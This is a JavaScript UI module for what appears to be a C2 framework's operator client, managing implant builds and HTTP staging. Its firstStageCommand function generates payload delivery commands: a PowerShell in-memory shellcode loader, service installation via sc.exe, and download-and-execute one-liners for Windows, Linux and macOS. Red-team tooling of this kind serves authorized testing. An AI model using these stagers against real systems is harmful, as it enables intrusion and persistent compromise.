(function (root, factory) {
  'use strict';
  const api = factory();
  if (typeof module === 'object' && module.exports) module.exports = api;
  if (root) root.BuildsUI = api;
})(typeof window !== 'undefined' ? window : globalThis, function () {
  'use strict';

  function escapeHTML(value) {
    return value == null ? '' : String(value).replace(/&/g, '&amp;').replace(/</g, '&lt;')
      .replace(/>/g, '&gt;').replace(/"/g, '&quot;').replace(/'/g, '&#39;');
  }
  function errorText(error) { return error && error.message ? error.message : String(error || 'Unknown error'); }
  function normalizeBuilds(value) {
    const unique = new Map();
    (Array.isArray(value) ? value : []).forEach(build => {
      const name = String(build && build.name || '').trim();
      if (!name || unique.has(name)) return;
      unique.set(name, {
        name,
        goos: String(build.goos || ''), goarch: String(build.goarch || ''),
        format: String(build.format || ''), mode: String(build.mode || ''),
        c2Urls: (Array.isArray(build.c2Urls) ? build.c2Urls : []).map(String).filter(Boolean),
        staged: build.staged === true,
        resourceId: Math.max(0, Number(build.resourceId) || 0),
      });
    });
    return [...unique.values()].sort((left, right) => left.name.localeCompare(right.name));
  }
  function normalizeStaging(value) {
    const unique = new Map();
    (Array.isArray(value) ? value : []).forEach(card => {
      const name = String(card && card.name || '').trim();
      if (!name || unique.has(name)) return;
      unique.set(name, {
        name,
        resourceId: Math.max(0, Number(card.resourceId) || 0),
        urls: [...new Set((Array.isArray(card.urls) ? card.urls : []).map(url => String(url || '').trim()).filter(Boolean))].sort(),
        error: String(card.error || ''),
      });
    });
    return [...unique.values()].sort((left, right) => left.name.localeCompare(right.name));
  }
  function setsEqual(left, right) {
    if (left.size !== right.size) return false;
    for (const value of left) if (!right.has(value)) return false;
    return true;
  }
  function shellQuote(value) { return `'${String(value).replace(/'/g, `'"'"'`)}'`; }
  function powerShellQuote(value) { return `'${String(value).replace(/'/g, "''")}'`; }
  function downloadName(build) {
    const base = String(build && build.name || 'first-stage').replace(/[^\p{L}\p{N}._-]+/gu, '_') || 'first-stage';
    const format = String(build && build.format || '').toLowerCase();
    const goos = String(build && build.goos || '').toLowerCase();
    if (format === 'shellcode') return base.endsWith('.bin') ? base : `${base}.bin`;
    if (format === 'shared') {
      const ext = goos === 'windows' ? '.dll' : goos === 'darwin' ? '.dylib' : '.so';
      return base.toLowerCase().endsWith(ext) ? base : `${base}${ext}`;
    }
    if (format === 'archive') return base.endsWith('.a') ? base : `${base}.a`;
    if (goos === 'windows' && ['exe', 'executable', 'service'].includes(format)) return base.toLowerCase().endsWith('.exe') ? base : `${base}.exe`;
    return base;
  }
  function windowsDownload(quotedUrl, quotedName) {
    return `[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12\n$stageUrl = ${quotedUrl}\n$stageFile = Join-Path $env:TEMP ${quotedName}\nInvoke-WebRequest -UseBasicParsing -Uri $stageUrl -OutFile $stageFile`;
  }
  function firstStageCommand(url, build) {
    const format = String(build && build.format || '').toLowerCase();
    const goos = String(build && build.goos || '').toLowerCase();
    const pUrl = powerShellQuote(url);
    const pName = powerShellQuote(downloadName(build));
    if (goos === 'windows') {
      if (format === 'shellcode') {
        return {
          label: 'PowerShell: download and load shellcode (match process architecture)',
          text: `[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12\n$stageUrl = ${pUrl}\n$stageBytes = (New-Object System.Net.WebClient).DownloadData($stageUrl)\n$stageApi = Add-Type -MemberDefinition @'\n[DllImport("kernel32.dll")] public static extern IntPtr VirtualAlloc(IntPtr address, UIntPtr size, uint allocationType, uint protection);\n[DllImport("kernel32.dll")] public static extern IntPtr CreateThread(IntPtr attributes, uint stackSize, IntPtr startAddress, IntPtr parameter, uint creationFlags, IntPtr threadId);\n[DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr handle, uint milliseconds);\n'@ -Name 'StageAPI' -PassThru\n$stageMemory = $stageApi::VirtualAlloc([IntPtr]::Zero, [UIntPtr]$stageBytes.Length, 0x3000, 0x40)\n[System.Runtime.InteropServices.Marshal]::Copy($stageBytes, 0, $stageMemory, $stageBytes.Length)\n$stageThread = $stageApi::CreateThread([IntPtr]::Zero, 0, $stageMemory, [IntPtr]::Zero, 0, [IntPtr]::Zero)\n[void]$stageApi::WaitForSingleObject($stageThread, 0xFFFFFFFF)`,
        };
      }
      const download = windowsDownload(pUrl, pName);
      if (format === 'service') {
        return {
          label: 'PowerShell (admin): download and install service',
          text: `${download}\nsc.exe create 'SliverStage' binPath= "$stageFile"\nsc.exe start 'SliverStage'`,
        };
      }
      if (format === 'exe' || format === 'executable') {
        return { label: 'PowerShell: download and run', text: `${download}\nStart-Process -FilePath $stageFile` };
      }
      return { label: 'PowerShell: download only', text: download };
    }
    if (goos === 'linux' || goos === 'darwin') {
      const qUrl = shellQuote(url);
      const qName = shellQuote(downloadName(build));
      const download = `curl --fail --location --output ${qName} ${qUrl}`;
      if (format === 'exe' || format === 'executable') {
        return {
          label: 'sh: download, set executable, and run',
          text: `set -e\n${download}\nchmod +x ${qName}\n${shellQuote(`./${downloadName(build)}`)}`,
        };
      }
      if (format === 'shellcode') {
        return { label: 'sh: download only; provide a compatible loader', text: download };
      }
      return { label: 'sh: download only', text: download };
    }
    return {
      label: 'Download only',
      text: `curl --fail --location --output ${shellQuote(downloadName(build))} ${shellQuote(url)}`,
    };
  }
  function selectedNames(session) {
    return session.builds.filter(build => session.draft.has(build.name)).map(build => build.name);
  }

  function pageMarkup() {
    return `<section id="builds-page" class="bld-page" aria-labelledby="bld-heading" aria-busy="false">
      <div class="bld-content">
        <header class="bld-heading"><div><div class="bld-eyebrow">Implant delivery</div><h1 id="bld-heading">Builds &amp; HTTP staging</h1><p>Download saved builds and choose which first stages active HTTP(S) listeners may serve.</p></div><button class="btn" type="button" data-bld-action="refresh" data-bld-refresh-label="full">Refresh</button></header>
        <div id="bld-feedback" class="bld-feedback" role="alert" hidden></div>
        <section class="bld-card" aria-labelledby="bld-allowlist-title">
          <header class="bld-card-head"><div><h2 id="bld-allowlist-title">Staging allowlist</h2><p>Checkbox edits are a draft. Nothing changes on the server until you apply the set.</p></div><span id="bld-dirty" class="bld-dirty" hidden>Unapplied changes</span></header>
          <div class="bld-replace-note"><strong>Replace-all:</strong> Apply replaces the complete server staging allowlist. Unchecked builds will be unstaged; applying an empty selection stages nothing.</div>
          <div class="bld-allowlist-actions"><span id="bld-selection">0 of 0 selected</span><div><button id="bld-discard" class="btn small" type="button" data-bld-action="discard" disabled>Discard</button><button id="bld-apply" class="btn small accent" type="button" data-bld-action="apply" disabled>Apply staging set</button></div></div>
          <div id="bld-build-list" class="bld-build-list"></div>
        </section>
        <section class="bld-card" aria-labelledby="bld-active-title">
          <header class="bld-card-head"><div><h2 id="bld-active-title">Active HTTP staging</h2><p>Effective server-side builds, ResourceIDs, and URLs from active HTTP(S) listener jobs.</p></div></header>
          <div id="bld-purpose" class="bld-purpose"><strong>First-stage download only.</strong> Never paste a staging URL into Generate as an implant C2 endpoint. Keep the implant's normal HTTP(S) C2 configuration unchanged.</div>
          <div id="bld-staging-list" class="bld-staging-list"></div>
        </section>
        <div id="bld-status" class="bld-status" role="status" aria-live="polite" aria-atomic="true"></div>
      </div>
    </section>`;
  }

  let active = null;

  function isCurrent(session) {
    const overlay = typeof document !== 'undefined' ? document.getElementById('modal-overlay') : null;
    return active === session && !session.closed && session.page.isConnected &&
      document.getElementById('builds-page') === session.page && !(overlay && overlay.classList.contains('hidden'));
  }
  function invalidate(session) {
    if (!session || session.closed) return;
    session.closed = true;
    session.refreshRequest++;
    session.observer?.disconnect();
    if (active === session) active = null;
  }
  function watch(session) {
    const overlay = document.getElementById('modal-overlay');
    if (!overlay || typeof MutationObserver === 'undefined') return;
    session.observer = new MutationObserver(() => { if (!isCurrent(session)) invalidate(session); });
    session.observer.observe(overlay, { attributes: true, attributeFilter: ['class'], childList: true, subtree: true });
  }
  function feedback(session, message = '') {
    if (!isCurrent(session)) return;
    const element = document.getElementById('bld-feedback');
    element.textContent = message;
    element.hidden = !message;
  }
  function isDirty(session) { return session.loadedBuilds && !setsEqual(session.draft, session.serverSet); }
  function loading(session) { return session.loadingBuilds || session.loadingStaging; }
  function updateActions(session) {
    if (!isCurrent(session)) return;
    const dirty = isDirty(session);
    const busy = session.busy;
    const selected = selectedNames(session).length;
    document.getElementById('bld-selection').textContent = `${selected} of ${session.builds.length} selected`;
    const dirtyElement = document.getElementById('bld-dirty');
    dirtyElement.hidden = !dirty;
    dirtyElement.textContent = dirty ? 'Unapplied changes' : '';
    const discard = document.getElementById('bld-discard');
    const apply = document.getElementById('bld-apply');
    discard.disabled = busy || session.loadingBuilds || !dirty;
    apply.disabled = busy || session.loadingBuilds || !session.loadedBuilds || !dirty;
    apply.textContent = session.applying ? 'Applying…' : 'Apply staging set';
    session.page.querySelectorAll('[data-bld-action="refresh"]').forEach(button => {
      button.disabled = busy;
      if (button.dataset.bldRefreshLabel === 'full') button.textContent = loading(session) ? 'Refreshing…' : 'Refresh';
    });
    session.page.querySelectorAll('[data-bld-stage-name], [data-bld-action="download"], [data-bld-action="delete"], [data-bld-action="copy-url"], [data-bld-action="copy-resource-id"], [data-bld-action="copy-command"]').forEach(control => { control.disabled = busy; });
    session.page.setAttribute('aria-busy', busy || loading(session) ? 'true' : 'false');
    document.getElementById('bld-status').textContent = session.busyMessage || (loading(session) ? 'Reading builds and active HTTP staging…' : '');
  }
  function stageState(session, build) {
    if (!build.staged) return { label: 'Not staged', className: 'off' };
    if (session.stagingError) return { label: 'Staging unavailable', className: 'warning' };
    if (session.loadingStaging || !session.loadedStaging) return { label: 'Checking…', className: 'pending' };
    const card = session.staging.find(item => item.name === build.name);
    if (!card) return { label: 'Staging unavailable', className: 'warning' };
    if (card.error) return { label: 'ResourceID error', className: 'warning' };
    if (card.urls.length) return { label: 'URL ready', className: 'ready' };
    return { label: 'Listener required', className: 'warning' };
  }
  function buildRows(session) {
    return session.builds.map(build => {
      const state = stageState(session, build);
      return `<tr><td class="bld-stage-check"><input type="checkbox" data-bld-stage-name="${escapeHTML(build.name)}" aria-label="Stage ${escapeHTML(build.name)}"${session.draft.has(build.name) ? ' checked' : ''}${session.busy ? ' disabled' : ''}></td><td class="bld-build-name" data-no-i18n title="${escapeHTML(build.name)}">${escapeHTML(build.name)}</td><td data-no-i18n>${escapeHTML(build.goos)}/${escapeHTML(build.goarch)}</td><td data-no-i18n>${escapeHTML(build.format || '—')}</td><td data-no-i18n>${escapeHTML(build.mode || '—')}</td><td><span class="bld-stage-state ${state.className}">${state.label}</span></td><td class="bld-c2" data-no-i18n>${build.c2Urls.length ? build.c2Urls.map(escapeHTML).join('<br>') : '—'}</td><td><div class="bld-row-actions"><button class="btn small" type="button" data-bld-action="download" data-bld-name="${escapeHTML(build.name)}"${session.busy ? ' disabled' : ''}>Download</button><button class="btn small danger" type="button" data-bld-action="delete" data-bld-name="${escapeHTML(build.name)}"${session.busy ? ' disabled' : ''}>Delete</button></div></td></tr>`;
    }).join('');
  }
  function renderBuilds(session) {
    if (!isCurrent(session)) return;
    const list = document.getElementById('bld-build-list');
    if (session.loadingBuilds && !session.loadedBuilds) {
      list.innerHTML = '<div class="bld-empty" role="status"><strong>Loading builds…</strong><p>Reading the teamserver build inventory and staged set.</p></div>';
    } else if (session.buildsError) {
      list.innerHTML = `<div class="bld-empty bld-error"><strong>Unable to load builds</strong><p data-no-i18n>${escapeHTML(session.buildsError)}</p><button class="btn small" type="button" data-bld-action="refresh">Retry</button></div>`;
    } else if (!session.builds.length) {
      list.innerHTML = '<div class="bld-empty"><strong>No builds yet</strong><p>Generate and save an implant first, then return here to configure HTTP staging.</p></div>';
    } else {
      list.innerHTML = `<div class="bld-table-wrap"><table class="bld-table"><caption class="bld-sr-only">Saved builds and draft staging allowlist</caption><thead><tr><th>Stage</th><th>Build</th><th>Target</th><th>Format</th><th>Mode</th><th>HTTP stage</th><th>C2</th><th>Actions</th></tr></thead><tbody>${buildRows(session)}</tbody></table></div>`;
    }
    updateActions(session);
  }
  function guidance(build) {
    const format = String(build && build.format || '').toLowerCase();
    if (format === 'shellcode') return '<strong>Shellcode:</strong> use the generated loader command or a compatible loader. Match the loader process architecture; a shellcode .bin is never double-clicked.';
    if (format === 'service') return '<strong>Service:</strong> the generated command downloads the service executable and installs it with sc.exe. Run it from an elevated PowerShell session.';
    if (['exe', 'executable'].includes(format)) return '<strong>Executable:</strong> the generated command downloads this build and runs it on the intended target. Copy the command for the target OS rather than the operator machine.';
    return '<strong>Other formats:</strong> the generated command downloads the artifact only. Use a loader or delivery workflow compatible with this format.';
  }
  function stagingCards(session) {
    return session.staging.map(card => {
      const build = session.builds.find(item => item.name === card.name) || { name: card.name };
      const resource = card.resourceId ? String(card.resourceId) : 'Unavailable';
      const formatLabel = build.format ? `<span class="bld-format" data-no-i18n>${escapeHTML(build.format)}</span>` : '<span class="bld-format">First stage</span>';
      const urls = card.urls.map((url, index) => {
        const command = firstStageCommand(url, build);
        return `<div class="bld-url-row"><code data-no-i18n>${escapeHTML(url)}</code><button class="btn small" type="button" data-bld-action="copy-url" data-bld-url="${escapeHTML(url)}"${session.busy ? ' disabled' : ''}>Copy URL</button>${index === 0 ? `<div class="bld-command"><span>${escapeHTML(command.label)}</span><pre data-no-i18n>${escapeHTML(command.text)}</pre><button class="btn small" type="button" data-bld-action="copy-command" data-bld-command="${escapeHTML(command.text)}"${session.busy ? ' disabled' : ''}>Copy command</button></div>` : ''}</div>`;
      }).join('');
      const prerequisite = !card.error && !card.urls.length ? `<div class="bld-listener-warning"><strong>No active HTTP(S) listener.</strong><p>Start an HTTP or HTTPS listener in Listeners, then refresh. No staging URL is available yet.</p><button class="btn small" type="button" data-bld-action="open-listeners">Open Listeners</button></div>` : '';
      return `<article class="bld-stage-card"><header><div><h3 data-no-i18n>${escapeHTML(card.name)}</h3><p class="bld-resource"><span>ResourceID:</span> <code data-no-i18n>${escapeHTML(resource)}</code>${card.resourceId ? `<button class="btn small bld-resource-copy" type="button" data-bld-action="copy-resource-id" data-bld-resource-id="${escapeHTML(resource)}"${session.busy ? ' disabled' : ''}>Copy ResourceID</button>` : ''}</p></div>${formatLabel}</header>${card.error ? `<div class="bld-card-error" role="alert">${escapeHTML(card.error)}</div>` : ''}${prerequisite}${urls ? `<div class="bld-urls">${urls}</div><p class="bld-format-guidance">${guidance(build)}</p>` : ''}</article>`;
    }).join('');
  }
  function renderStaging(session) {
    if (!isCurrent(session)) return;
    const list = document.getElementById('bld-staging-list');
    if (session.loadingStaging && !session.loadedStaging) {
      list.innerHTML = '<div class="bld-empty" role="status"><strong>Loading active staging…</strong><p>Reading staged ResourceIDs and active HTTP(S) listener jobs.</p></div>';
    } else if (session.stagingError) {
      list.innerHTML = `<div class="bld-empty bld-error"><strong>Unable to load HTTP staging</strong><p data-no-i18n>${escapeHTML(session.stagingError)}</p><button class="btn small" type="button" data-bld-action="refresh">Retry</button></div>`;
    } else if (!session.staging.length) {
      list.innerHTML = '<div class="bld-empty"><strong>No active staged builds</strong><p>Select one or more builds above and apply the staging set. An empty applied set serves no first stages.</p></div>';
    } else {
      list.innerHTML = `<div class="bld-stage-grid">${stagingCards(session)}</div>`;
    }
    updateActions(session);
  }
  function render(session) {
    renderBuilds(session);
    renderStaging(session);
    updateActions(session);
  }

  async function refreshInventory(session, options = {}) {
    if (!isCurrent(session) || (session.busy && !options.force)) return;
    const request = ++session.refreshRequest;
    const hadLoadedBuilds = session.loadedBuilds;
    const draftSnapshot = new Set(session.draft);
    const preserveDirty = options.preserveDirty !== false && hadLoadedBuilds && isDirty(session);
    session.loadingBuilds = true;
    session.loadingStaging = true;
    session.buildsError = '';
    session.stagingError = '';
    feedback(session);
    render(session);
    const app = App();
    const loadBuilds = (async () => {
      try {
        const value = await app.GetBuildHistory();
        if (!isCurrent(session) || request !== session.refreshRequest) return;
        session.builds = normalizeBuilds(value);
        session.serverSet = new Set(session.builds.filter(build => build.staged).map(build => build.name));
        const available = new Set(session.builds.map(build => build.name));
        const preserveDraft = hadLoadedBuilds && (preserveDirty || !setsEqual(session.draft, draftSnapshot));
        session.draft = preserveDraft ? new Set([...session.draft].filter(name => available.has(name))) : new Set(session.serverSet);
        session.loadedBuilds = true;
      } catch (error) {
        if (!isCurrent(session) || request !== session.refreshRequest) return;
        session.buildsError = errorText(error);
      } finally {
        if (isCurrent(session) && request === session.refreshRequest) {
          session.loadingBuilds = false;
          render(session);
        }
      }
    })();
    const loadStaging = (async () => {
      try {
        const value = await app.ListHTTPStaging();
        if (!isCurrent(session) || request !== session.refreshRequest) return;
        session.staging = normalizeStaging(value);
        session.loadedStaging = true;
      } catch (error) {
        if (!isCurrent(session) || request !== session.refreshRequest) return;
        session.stagingError = errorText(error);
      } finally {
        if (isCurrent(session) && request === session.refreshRequest) {
          session.loadingStaging = false;
          render(session);
        }
      }
    })();
    await Promise.all([loadBuilds, loadStaging]);
  }

  async function apply(session) {
    if (!isCurrent(session) || session.busy || session.loadingBuilds || !isDirty(session)) return;
    const names = selectedNames(session);
    session.busy = true;
    session.applying = true;
    session.busyMessage = names.length ? 'Applying the complete staging allowlist…' : 'Applying an empty staging allowlist; every build will be unstaged…';
    feedback(session);
    render(session);
    try {
      await App().SetStagedBuilds(names);
      if (!isCurrent(session)) return;
      session.serverSet = new Set(names);
      session.draft = new Set(names);
      session.builds.forEach(build => { build.staged = session.serverSet.has(build.name); });
      session.loadedBuilds = true;
      session.staging = [];
      session.loadedStaging = false;
      toast('ok', names.length ? 'Staging set applied' : 'Staging set cleared; no builds are staged');
      session.busyMessage = 'Staging set applied. Refreshing effective URLs…';
      await refreshInventory(session, { force: true, preserveDirty: false });
    } catch (error) {
      if (isCurrent(session)) feedback(session, `Unable to apply staging set: ${errorText(error)}`);
    } finally {
      if (isCurrent(session)) {
        session.busy = false;
        session.applying = false;
        session.busyMessage = '';
        render(session);
      }
    }
  }

  async function download(session, name) {
    if (!isCurrent(session) || session.busy) return;
    session.busy = true;
    session.busyMessage = 'Downloading build…';
    feedback(session);
    render(session);
    try {
      if (typeof languageSynced === 'function') await languageSynced();
      if (!isCurrent(session)) return;
      const result = await App().RegenerateBuild(name).catch(error => ({ error: errorText(error) }));
      if (!isCurrent(session)) return;
      if (result.error) toast('err', `Regenerate failed: ${result.error}`);
      else toast('ok', `Saved to ${result.path}`);
    } finally {
      if (isCurrent(session)) {
        session.busy = false;
        session.busyMessage = '';
        render(session);
      }
    }
  }

  async function remove(session, name) {
    if (!isCurrent(session) || session.busy) return;
    session.busy = true;
    session.busyMessage = 'Reviewing build deletion…';
    feedback(session);
    render(session);
    try {
      const confirmed = await uiConfirm(`Delete build ${escapeHTML(name)}?`, { title: 'Delete build', okLabel: 'Delete', danger: true });
      if (!isCurrent(session) || !confirmed) return;
      session.busyMessage = 'Deleting build…';
      updateActions(session);
      await App().DeleteBuild(name);
      if (!isCurrent(session)) return;
      session.draft.delete(name);
      session.serverSet.delete(name);
      toast('ok', `Deleted build ${name}`);
      await refreshInventory(session, { force: true });
    } catch (error) {
      if (isCurrent(session)) feedback(session, `Delete failed: ${errorText(error)}`);
    } finally {
      if (isCurrent(session)) {
        session.busy = false;
        session.busyMessage = '';
        render(session);
      }
    }
  }

  async function copy(session, text, kind) {
    if (!isCurrent(session) || session.busy || !text) return;
    try {
      if (!navigator.clipboard || typeof navigator.clipboard.writeText !== 'function') throw new Error('Clipboard is unavailable');
      await navigator.clipboard.writeText(text);
      const message = kind === 'command' ? 'Command copied' : kind === 'resource' ? 'ResourceID copied' : 'Staging URL copied';
      if (isCurrent(session)) toast('ok', message);
    } catch (error) {
      if (isCurrent(session)) toast('err', `Copy failed: ${errorText(error)}`);
    }
  }

  function bind(session) {
    session.page.addEventListener('change', event => {
      const checkbox = event.target.closest('[data-bld-stage-name]');
      if (!checkbox || !isCurrent(session) || session.busy) return;
      const name = checkbox.dataset.bldStageName;
      if (checkbox.checked) session.draft.add(name); else session.draft.delete(name);
      feedback(session);
      updateActions(session);
    });
    session.page.addEventListener('click', event => {
      const button = event.target.closest('[data-bld-action]');
      if (!button || !isCurrent(session)) return;
      const action = button.dataset.bldAction;
      if (action === 'refresh') { if (!session.busy) refreshInventory(session); }
      else if (action === 'discard' && !session.busy) {
        session.draft = new Set(session.serverSet);
        feedback(session);
        renderBuilds(session);
      } else if (action === 'apply') apply(session);
      else if (action === 'download') download(session, button.dataset.bldName);
      else if (action === 'delete') remove(session, button.dataset.bldName);
      else if (action === 'copy-url') copy(session, button.dataset.bldUrl, 'url');
      else if (action === 'copy-resource-id') copy(session, button.dataset.bldResourceId, 'resource');
      else if (action === 'copy-command') copy(session, button.dataset.bldCommand, 'command');
      else if (action === 'open-listeners' && typeof openListenersPanel === 'function') openListenersPanel();
    });
  }

  async function open() {
    if (typeof openViewPanel !== 'function') return;
    invalidate(active);
    openViewPanel('_builds', 'Builds & HTTP staging', pageMarkup());
    const page = document.getElementById('builds-page');
    if (!page) return;
    const session = {
      page, closed: false, observer: null, builds: [], staging: [],
      serverSet: new Set(), draft: new Set(), loadedBuilds: false, loadedStaging: false,
      refreshRequest: 0, loadingBuilds: false, loadingStaging: false,
      buildsError: '', stagingError: '', busy: false, applying: false, busyMessage: '',
    };
    active = session;
    watch(session);
    page.closest('.modal-body')?.classList.add('builds-modal-body');
    bind(session);
    render(session);
    await refreshInventory(session);
  }

  async function refresh() {
    if (active && isCurrent(active) && !active.busy) await refreshInventory(active);
  }

  return { open, refresh, normalizeBuilds, normalizeStaging, setsEqual, firstStageCommand, downloadName };
});
